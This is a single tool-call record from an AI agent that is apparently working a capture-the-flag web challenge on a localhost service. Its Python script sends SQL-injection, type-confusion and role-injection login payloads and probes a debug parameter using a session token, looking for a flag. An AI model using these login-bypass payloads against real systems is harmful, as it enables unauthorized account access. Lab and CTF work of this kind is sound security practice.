# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试登录注入/类型混淆绕过载荷与 POST debug 参数","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, re\n\ndef recv_all(s, wait=1.0):\n    s.settimeout(wait)\n    data = b\"\"\n    try:\n        while True:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n    except socket.timeout: pass\n    return data\n\ndef send_raw(pkt):\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=5)\n    s.sendall(pkt)\n    d = recv_all(s)\n    s.close()\n    return d\n\ndef login_raw(body, ct=\"application/x-www-form-urlencoded\"):\n    pkt = f\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nContent-Type: {ct}\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\".encode()\n    return send_raw(pkt)\n\npayloads = [\n    (\"username=admin' --\u0026password=x\", \"url\"),\n    (\"username=admin' OR '1'='1\u0026password=x\", \"url\"),\n    (\"username=admin\u0026password[]=\u0026username[]=admin\", \"url\"),\n    (\"username=admin\u0026password=test\u0026admin=1\u0026role=admin\", \"url\"),\n    ('{\"username\":\"admin\",\"password\":\"test\"}', \"application/json\"),\n    ('{\"username\":\"admin\",\"password\":null}', \"application/json\"),\n    ('{\"username\":\"admin\",\"password\":[\"test\",\"test\"]}', \"application/json\"),\n    ('{\"username\":\"admin\",\"role\":\"admin\",\"password\":\"x\"}', \"application/json\"),\n]\nfor body, ct in payloads:\n    d = login_raw(body, ct)\n    head = d.split(b\"\\r\\n\")[0]\n    txt = d\n    st = \"302\" if b\"302\" in head else (\"err:\"+re.search(rb\"error-message\"\u003e([^\u003c]*)\u003c\", txt).group(1).decode() if re.search(rb\"error-message\"\u003e([^\u003c]*)\u003c\", txt) else \"?\")\n    print(f\"{body[:50]!r} ct={ct[:20]} -\u003e {st}\")\n\n# POST wifi_settings?debug=session\ntok = \"4DcbaV8oziQ7-oTWqTX_PTu1uY--RCxoUTGYvIYNu8M\"\nbody = \"ssid=a\u0026password=b\u0026security=None\"\npkt = f\"POST /wifi_settings?debug=session HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nCookie: session={tok}\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\".encode()\nd = send_raw(pkt)\nm = re.search(rb'modal-body\"\u003e(.*?)\u003c/div', d, re.S)\nprint(\"wifi POST debug=session modal:\", m.group(1).strip()[:120] if m else b\"none\", \"| flag:\", b\"flag{\" in d.lower())\nEOF"},"identifier":"login_bypass_payloads"}
```

